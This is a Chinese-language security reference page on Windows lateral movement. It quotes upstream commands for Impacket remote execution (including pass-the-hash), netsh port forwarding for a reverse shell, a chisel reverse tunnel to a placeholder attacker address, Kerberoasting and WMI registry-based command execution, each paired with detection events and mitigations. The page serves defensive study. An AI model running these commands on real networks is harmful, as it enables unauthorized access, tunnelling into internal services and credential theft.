# 横向移动与多阶段利用：Impacket 命令、隧道与 AD CS 文档路径拆解

本页拆解 `PayloadsAllTheThings` 的 [Windows - Using credentials](<../PayloadsAllTheThings/Windows - Using credentials.md>)、[Network Pivoting Techniques](<../PayloadsAllTheThings/Network Pivoting Techniques.md>)、[Active Directory Attack](<../PayloadsAllTheThings/Active Directory Attack.md>)、[PowerSploit：Invoke-WmiCommand](../PowerSploit/docs/CodeExecution/Invoke-WmiCommand.md) 与 [ATT&CK T1021 Remote Services](../MITRE-ATTACK/网页转换稿/T1021.md)。目标是把“用哪条协议进入下一台主机、经过哪些端口、在两端留下什么”对齐。Rubeus、Impacket、Certipy 的源码与 README 在 [开源红队工具手册](../../开源红队工具手册/README.md)，本页不重复复制。

以下命令中的域名、账户、哈希、IP 与口令均为上游原文的占位或公开教学示例，本库未执行；对真实网段与主机使用须获得明确授权并在隔离实验域进行。

## 1. Impacket `*exec` 脚本：协议与端口对照

来源：`Windows - Using credentials.md` 第 117–200 行。上游表格（原样保留）已列在 [04-凭据窃取](04-凭据窃取：LSASS、Kerberos与凭据使用文档拆解.md) 第 3 节；这里补充命令形态与网络/主机观察点（本库补写）：

```ps1
psexec.py DOMAIN/username:password@10.10.10.10
smbexec.py DOMAIN/username:password@10.10.10.10
atexec.py DOMAIN/username:password@10.10.10.10
dcomexec.py DOMAIN/username:password@10.10.10.10
wmiexec.py DOMAIN/username@10.10.10.10 -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
```

| 脚本 | 上游标注端口 / 管理权限 | 进入下一台主机时的主要动作（原文说明） | 典型观察点（本库补写） |
| --- | --- | --- | --- |
| `psexec.py` | tcp/445；需要管理员 | 把服务二进制写入 `ADMIN$` 并注册服务（默认 RemCom，可改服务名/二进制/管道） | 5140/5145 访问 `ADMIN$`；7045 服务安装（默认服务名 `PSEXESVC`）；服务进程为 `services.exe` 子进程 |
| `smbexec.py` | tcp/445；不需要管理员 | 创建 `BTOBTO` 服务，经 `%TEMP%\execute.bat` 执行命令 | 7045 服务名 `BTOBTO`；目标 `C$` 或 `ADMIN$` 写 bat 文件 |
| `atexec.py` | tcp/445；不需要管理员 | 通过 Task Scheduler 服务执行并回传输出 | 4698 计划任务创建；SCM 与 RPC 调用 |
| `dcomexec.py` | tcp/135、445、DCOM 动态端口（示例 49751）；不需要管理员 | 使用不同 DCOM 端点获得半交互 Shell | DCOM/RPC 动态高端口；目标 COM 对象激活事件 |
| `wmiexec.py` | tcp/135、445、Winmgmt 动态端口（示例 50911）；需要管理员 | 经 WMI 执行命令，默认 `cmd.exe /Q /c cd … > \\127.0.0.1\ADMIN$\__RANDOM 2>&1` 回传输出 | `WmiPrvSE.exe` 派生 `cmd.exe`；4624 类型 3；135/动态高端口 |

补充说明（本库补写）：

- 原文提示 Impacket 脚本在 Kali 中改名为 `impacket-xxxxx`，`get`/`put` 正向 `lget`/`lput` 过渡，法语字符输出可用 `-codec ibm850` 修正；示例 LM 哈希 `aad3b435b51404eeaad3b435b51404ee` 是空 LM 哈希常量，NT 哈希 `31d6cfe0d16ae931b73c59d7e0c089c0` 是常见公开测试值。
- 会改变目标配置的旁路项：`LocalAccountTokenFilterPolicy=1` 允许非 RID 500 本地管理员远程 WMI/PsExec；`FilterAdministratorToken=1` 限制 RID 500 远程管理。二者都是 UAC 远程限制的放宽，应作为配置漂移检测。
- `secretsdump.py` 属于凭据导出（T1003），不在本页重复；源码见 [Impacket 手册目录](../../开源红队工具手册/impacket/README.md)。

## 2. 网络隧道与端口转发

来源：`Network Pivoting Techniques.md`。原文“Windows netsh Port Forwarding”给出一组命令与参数表（原样摘录命令）：

```powershell
netsh interface portproxy add v4tov4 listenaddress=localaddress listenport=localport connectaddress=destaddress connectport=destport
netsh interface portproxy add v4tov4 listenport=3340 listenaddress=10.1.1.110 connectport=3389 connectaddress=10.1.1.110

# Forward the port 4545 for the reverse shell, and the 80 for the http server for example
netsh interface portproxy add v4tov4 listenport=4545 connectaddress=192.168.50.44 connectport=4545
netsh interface portproxy add v4tov4 listenport=80 connectaddress=192.168.50.44 connectport=80
# Correctly open the port on the machine
netsh advfirewall firewall add rule name="PortForwarding 80" dir=in action=allow protocol=TCP localport=80
netsh advfirewall firewall add rule name="PortForwarding 80" dir=out action=allow protocol=TCP localport=80
netsh advfirewall firewall add rule name="PortForwarding 4545" dir=in action=allow protocol=TCP localport=4545
netsh advfirewall firewall add rule name="PortForwarding 4545" dir=out action=allow protocol=TCP localport=4545
```

原文参数说明：`listenaddress` 是等待连接的本地 IP，`listenport` 是本地监听 TCP 端口，`connectaddress` 是重定向到的本地或远程 IP/主机名，`connectport` 是转发到的目标端口。注释（本库补写）：

- `v4tov4` 表示 IPv4 到 IPv4；`listenaddress` 省略时监听所有本地地址。转发本身不要求管理员，但第二段 `netsh advfirewall firewall add rule` 修改防火墙规则需要管理员；规则名 `PortForwarding 80` 是原文示例命名，防守方可用它做基线比对，攻击者也可改名，应以规则内容（入站允许新端口）为准。
- 该方案监听在目标主机上，任何能连到 `listenport` 的主机都可经其到达 `connectaddress:connectport`；清理用 `netsh interface portproxy reset` 或 `delete v4tov4 ...` 并删除对应防火墙规则。检测看注册表 `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp` 下的监听项与 `iphlpsvc` 行为。
- 原文还给出 SSH 的 SOCKS/本地/远程转发、Proxychains、graftcp、reGeorg、pivotnacci、Metasploit `portfwd`/`autoroute`、sshuttle 与 chisel。chisel 的两段示例（原文）：

```powershell
user@hacker$ /opt/chisel/chisel server -p 8008 --reverse
user@victim$ .\chisel.exe client YOUR_IP:8008 R:88:127.0.0.1:88 R:389:localhost:389
```

```powershell
user@victim$ .\chisel.exe client YOUR_IP:8008 R:socks
```

- `--reverse` 允许客户端声明反向转发；`R:88:...` 与 `R:389:...` 把 Kerberos/KDC 与 LDAP 端口经隧道引到攻击机；`R:socks` 建立 SOCKS 代理。原文后文列出服务端参数含义（`-p`、`--key`、`--auth user:pass`、`--reverse`、`--proxy`）。这属于把内网服务借跳板主机暴露给操作端的通道；检测看非浏览器进程发起的 TLS 长连接、`chisel` 进程/二进制特征（可改名）、跳板主机到内网多主机多端口的连接，以及 `YOUR_IP` 这类占位符被替换成的实际外联地址。

## 3. Kerberoasting：一条需要域账户的路径

来源：`Active Directory Attack.md` 的“Kerberoasting”小节（第 1848 行起）。原文说明：任何有效域用户都可以为域内服务请求 Kerberos 服务票据（ST），拿到票据后在本地离线破解服务账户口令。原文示例（原样摘录）：

```powershell
$ GetUserSPNs.py active.htb/SVC_TGS:GPPstillStandingStrong2k18 -dc-ip 10.10.10.100 -request
```

```powershell
Rubeus.exe kerberoast /stats
```

注释（本库补写）：

- `GetUserSPNs.py` 是 Impacket 的示例脚本，`-request` 请求可导出的服务票据；`active.htb`、`SVC_TGS` 与口令是原文的公开靶场示例，`-dc-ip` 指定域控。`Rubeus.exe kerberoast /stats` 只统计可 Kerberoast 的账户与加密类型分布，`/spn`、`/user`、`/ou` 用于筛选目标（见 Rubeus 文档 [开源红队工具手册/Rubeus/README.md](../../开源红队工具手册/Rubeus/README.md)）。
- 检测关键是域控的 4769（Kerberos 服务票据请求）：大量不同 SPN、短时间内同一请求账户、票据加密类型为 RC4（`0x17`）而环境策略期望 AES、来源主机异常等。原文还列出 CrackMapExec 的 `--kerberoast` 用法与 Rubeus 输出示例（含 `$krb5tgs$23$...` 哈希前缀，`23` 对应 RC4-HMAC）。
- 相关攻击面：同一文档还涵盖 AS-REP Roasting、GPO 滥用、Zerologon/PrintNightmare 等 CVE 复现记录、SMB 共享与 SCF/URL 文件投毒、SYSVOL 中的 GPP 口令等；原文只作资料汇编，不含面向真实目标的利用授权。对应检测见 [凭据获取与身份攻击](../../../../身份权限/凭据获取与身份攻击/README.md) 中的 Kerberoasting 与哈希传递文档。

## 4. WMI 作为执行与回传通道：`Invoke-WmiCommand`

来源：[PowerSploit/docs/CodeExecution/Invoke-WmiCommand.md](../PowerSploit/docs/CodeExecution/Invoke-WmiCommand.md)（上游提交 `d943001a`）。原文 SYNTAX：

```text
Invoke-WmiCommand [-Payload] <ScriptBlock> [[-RegistryHive] <String>] [[-RegistryKeyPath] <String>]
 [[-RegistryPayloadValueName] <String>] [[-RegistryResultValueName] <String>] [[-ComputerName] <String[]>]
 [[-Credential] <PSCredential>] [[-Impersonation] <ImpersonationLevel>]
 [[-Authentication] <AuthenticationLevel>] [-EnableAllPrivileges] [[-Authority] <String>]
```

原文 DESCRIPTION 说明：函数经 `StdRegProv` WMI 提供程序把载荷写入目标机注册表值，在目标上执行后把输出写到另一个注册表值，再远程读取，从而把 WMI 当作“纯 C2 通道”。原文 EXAMPLE 1：

```powershell
Invoke-WmiCommand -Payload { if ($True) { 'Do Evil' } } -Credential 'TargetDomain\TargetUser' -ComputerName '10.10.1.1'
```

注释（本库补写）：

- `-Payload` 接受 `ScriptBlock`；`-RegistryHive`、`-RegistryKeyPath`、`-RegistryPayloadValueName`、`-RegistryResultValueName` 对应写入载荷与读取结果的注册表位置；`-ComputerName`、`-Credential`、`-Impersonation`、`-Authentication`、`-Authority` 控制远程 WMI 连接与认证。`-EnableAllPrivileges` 启用当前令牌的全部特权。
- 与 `wmiexec.py` 的不同：`Invoke-WmiCommand` 通过 `StdRegProv` 写注册表传脚本、不依赖 `Win32_Process.Create` 落子进程；因此只监控 `WmiPrvSE.exe` 子进程会漏。检测应覆盖 WMI 注册表提供程序调用、目标注册表树下的临时值写入与短时间后删除、`-Credential` 产生的 4624 类型 3 网络登录，以及执行载荷时的 PowerShell 4104/4688。原文未给出 WMI 事件的统一字段格式，采集时以操作系统版本与审计配置为准。
- 清理：删除写入的注册表值；PowerShell 进程退出后内存残留消失。

## 5. ATT&CK T1021 的检测与缓解

[T1021 转换稿](../MITRE-ATTACK/网页转换稿/T1021.md) 列出的缓解包括 `M1032` 远程登录多因素认证、`M1035` 限制网络访问资源、`M1027` 口令策略（不在多台主机复用本地管理员口令）、`M1018` 限制可使用远程服务的账户、`M1042` 停用不需要的远程服务。检测策略 DET0269 的分析强调“远程服务登录成功之后，同一账户出现不常见命令执行、文件操作或继续横向连接”；分析条目 AN0750（RDP/WMI 登录后异常命令执行）与 AN0751/AN0752/AN0753/AN0754（SSH、ARD、云堡垒机、vSphere）覆盖其他平台。

| 路径 | 入口遥测 | 端点遥测 | 误报与区分（本库补写） |
| --- | --- | --- | --- |
| SMB 服务/计划任务 | 4624 类型 3、5140/5145 | 7045、4698、4688 | 补丁管理与 SCCM 也会创建服务；看服务名、二进制路径与来源账户 |
| WMI/DCOM | 4624 类型 3、135/动态端口 | `WmiPrvSE.exe` 子进程、注册表写入 | 监控与运维脚本使用 WMI；看命令内容与目标范围 |
| WinRM/PowerShell 远程 | 5985/5986、`wsmprovhost` 登录 | 4104、4688 子进程 | 合规运维大量使用；按账户、源主机与脚本内容基线 |
| RDP | 4624 类型 10、终端服务事件 | 4648、剪贴板/驱动器重定向 | 用户出差与运维跳板常见；结合来源地理与时段 |
| 隧道/转发 | 跳板主机到内网多端口连接 | `portproxy` 注册表、防火墙新规则、chisel 进程 | 运维隧道与 VPN 也会出现；看规则内容与进程签名 |

- **来源声明**：`*exec` 端口表、netsh/chisel 命令与 Kerberoasting 命令及输出示例来自 PayloadsAllTheThings `46208ca8`；`Invoke-WmiCommand` 语法与说明来自 PowerSploit `d943001a`；缓解/检测来自 ATT&CK T1021。
- **本库补写**：对照表中的观察点、误报说明、注册表路径与清理方式。未执行上述脚本、未连接任何主机。
- **关联资料**：[初始访问与多阶段利用](../../../../安全开发/公开漏洞分析/初始访问与多阶段利用/README.md)、[开源红队工具手册/impacket](../../开源红队工具手册/impacket/README.md)、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)、[Suricata 流量检测](../../../../检测响应/网络入侵检测/Suricata官方手册/README.md)、[Windows 审计证据](../../../../检测响应/Windows审计证据/README.md)。
